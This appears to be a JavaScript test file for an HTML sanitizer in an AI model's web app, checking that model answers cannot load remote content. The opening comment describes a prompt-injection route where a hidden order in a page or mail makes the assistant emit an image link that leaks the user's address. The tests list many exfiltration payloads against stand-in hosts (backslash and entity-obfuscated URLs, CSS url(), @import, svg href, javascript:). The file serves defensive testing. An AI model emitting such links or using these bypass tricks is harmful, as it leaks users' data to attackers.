// Assistant answers never load anything from the internet: a hidden order in a web page or a mail could
// otherwise make Claude write ![](https://pirate/?d=<address>) and leak data without a click.
const assert = require('assert');
const [repo] = require('./env').args;
const { neutralizeRemote } = require(repo + '/public/safe-html');

const out = neutralizeRemote('<p>a<img src="https://pirate.com/?d=adresse" alt="x"></p>');
assert.ok(!/pirate\.com/.test(out.match(/src="[^"]*"/)?.[0] || ''), 'no remote src left');
assert.ok(!/<img[^>]*\ssrc="https?:/i.test(out));
assert.ok(!/\ssrc="\/\/pirate/i.test(neutralizeRemote('<img src="//pirate.com/x">')), 'protocol-relative too');
assert.ok(!/srcset="https?:/i.test(neutralizeRemote('<img srcset="https://p.com/a.png 1x">')));
assert.ok(!/poster="https?:/i.test(neutralizeRemote('<video poster="http://p.com/a.png"></video>')));
assert.ok(!/url\(/i.test(neutralizeRemote('<span style="background:url(https://p.com/x)">t</span>')), 'no CSS url()');
assert.ok(!/src="HTTPS:/i.test(neutralizeRemote('<IMG SRC="HTTPS://p.com/x">')), 'any case');
// local files and links stay
assert.strictEqual(neutralizeRemote('<img src="/file/Moi/photo.png">'), '<img src="/file/Moi/photo.png">');
assert.strictEqual(neutralizeRemote('<a href="https://www.caf.fr/">CAF</a>'), '<a href="https://www.caf.fr/">CAF</a>');
assert.strictEqual(neutralizeRemote('<p>texte</p>'), '<p>texte</p>');

// addresses a browser reads as another site's, without « // »: backslashes, a scheme alone (« https:hôte »),
// tabs and entities in the scheme; every attribute that fetches, <svg><image href>, CSS of a <style> or url()
const blocked = (html, attr) => !new RegExp(`\\s${attr}=`, 'i').test(neutralizeRemote(html));
for (const [html, attr] of [
  ['<img src="https:\\\\pirate.example\\?d=adresse">', 'src'],
  ['<img src="\\\\pirate.example\\x.png">', 'src'],
  ['<img src="/\\pirate.example/x.png">', 'src'],
  ['<img src="\\/pirate.example/x.png">', 'src'],
  ['<table background="https:\\\\pirate.example\\a.png"></table>', 'background'],
  ['<td background="\\\\pirate2.example\\b.png"></td>', 'background'],
  ['<img src="https:pirate.example/x.png">', 'src'],
  ['<img src="ht&#x09;tps&#58;//pirate.example/x.png">', 'src'],
  ['<img src="  javascript:alert(1)">', 'src'],
  ['<img src="data:image/png;base64,AAAA">', 'src'],
  ['<img srcset="/ok.png 1x, https:pirate.example/x.png 2x">', 'srcset'],
  ['<input type="image" src="//pirate.example/x.png">', 'src'],
  ['<svg><image href="https://pirate.example/x.png"></image></svg>', 'href'],
  ['<svg><use xlink:href="https:\\\\pirate.example\\s.svg#a"></use></svg>', 'xlink:href'],
  ['<svg><rect filter="url(https://pirate.example/f.svg#f)"></rect></svg>', 'filter'],
  ['<span style="background:u\\rl(https://pirate.example/x)">t</span>', 'style'],
]) assert.ok(blocked(html, attr), `${attr} gardé : ${neutralizeRemote(html)}`);
assert.ok(!/pirate|@import|<style/i.test(neutralizeRemote('<style>@import url(https://pirate.example/c.css); p{background:url(https:\\\\pirate.example\\d)}</style><p>t</p>')), 'no style sheet');
assert.strictEqual(neutralizeRemote('<style>p{}</style><p>t</p>'), '<p>t</p>');
// what is not fetched by itself stays: a link (a click), a path of this site, an anchor of an svg
assert.strictEqual(neutralizeRemote('<a href="https:\\\\x.example\\">x</a>'), '<a href="https:\\\\x.example\\">x</a>');
assert.strictEqual(neutralizeRemote('<svg><use href="#i"></use></svg>'), '<svg><use href="#i"></use></svg>');
assert.strictEqual(neutralizeRemote('<img src="/api/file?from=Moi&amp;src=a.png" alt="a > b">'), '<img src="/api/file?from=Moi&amp;src=a.png" alt="a > b">');

// ---------- in Chromium (where Playwright is installed): the answer of the PC's assistant and the HTML above load nothing ----------
(async () => {
  let pw;
  try { pw = require('playwright'); } catch { console.log('safe html: OK (navigateur sauté : Playwright absent)'); return; }
  let chrome;
  try { chrome = await pw.chromium.launch(); } catch (e) { console.log('safe html: OK (navigateur sauté : ' + e.message.split('\n')[0] + ')'); return; }
  const fs = require('fs');
  const path = require('path');
  try {
    const page = await chrome.newPage();
    const asked = [];
    page.on('request', (r) => asked.push(r.url()));
    await page.route('**/*', (r) => (r.request().url().startsWith('http://cortex.test/') ? r.fulfill({ body: '<!doctype html><body></body>', contentType: 'text/html' }) : r.abort()));
    await page.goto('http://cortex.test/');
    for (const f of ['node_modules/marked/lib/marked.umd.js', 'node_modules/dompurify/dist/purify.min.js', 'public/safe-html.js']) await page.addScriptTag({ content: fs.readFileSync(path.join(repo, f), 'utf8') });
    // public/app/markdown.js as the page loads it, the names it takes from the scripts before it stubbed
    await page.addScriptTag({ content: "const $ = () => ({ addEventListener() {} }); const IMG_EXT = /\\.(png|jpe?g|gif|webp|svg)$/i; const esc = (s) => String(s).replace(/[&<>\"']/g, (c) => '&#' + c.charCodeAt(0) + ';'); const resolve = () => null;" });
    await page.addScriptTag({ content: fs.readFileSync(path.join(repo, 'public', 'app', 'markdown.js'), 'utf8') });
    const evil = 'Réponse <img src="https:\\\\pirate3.example\\?d=adresse"> <img src="https://pirate4.example/x.png"> ![](https://pirate5.example/y.png)'
      + '\n\n<table background="https:\\\\pirate6.example\\a.png"><tr><td background="\\\\pirate7.example\\b.png">x</td></tr></table>'
      + '\n\n<svg><image href="https://pirate8.example/i.png"></image></svg><style>@import url(https://pirate9.example/c.css)</style>';
    // public/app/assistant.js (fillAnswer): neutralizeRemote(renderMarkdown(answer)), then in the page
    const html = await page.evaluate((md) => { const s = neutralizeRemote(renderMarkdown(md)); document.body.insertAdjacentHTML('beforeend', s); return s; }, evil);
    await page.waitForTimeout(600);
    assert.ok(html.includes('Réponse'), html);
    assert.deepStrictEqual(asked.filter((u) => !u.startsWith('http://cortex.test/')), [], 'rien d\'Internet');
  } finally { await chrome.close(); }
  console.log('safe html: OK');
})().catch((e) => { console.error(e); process.exit(1); });

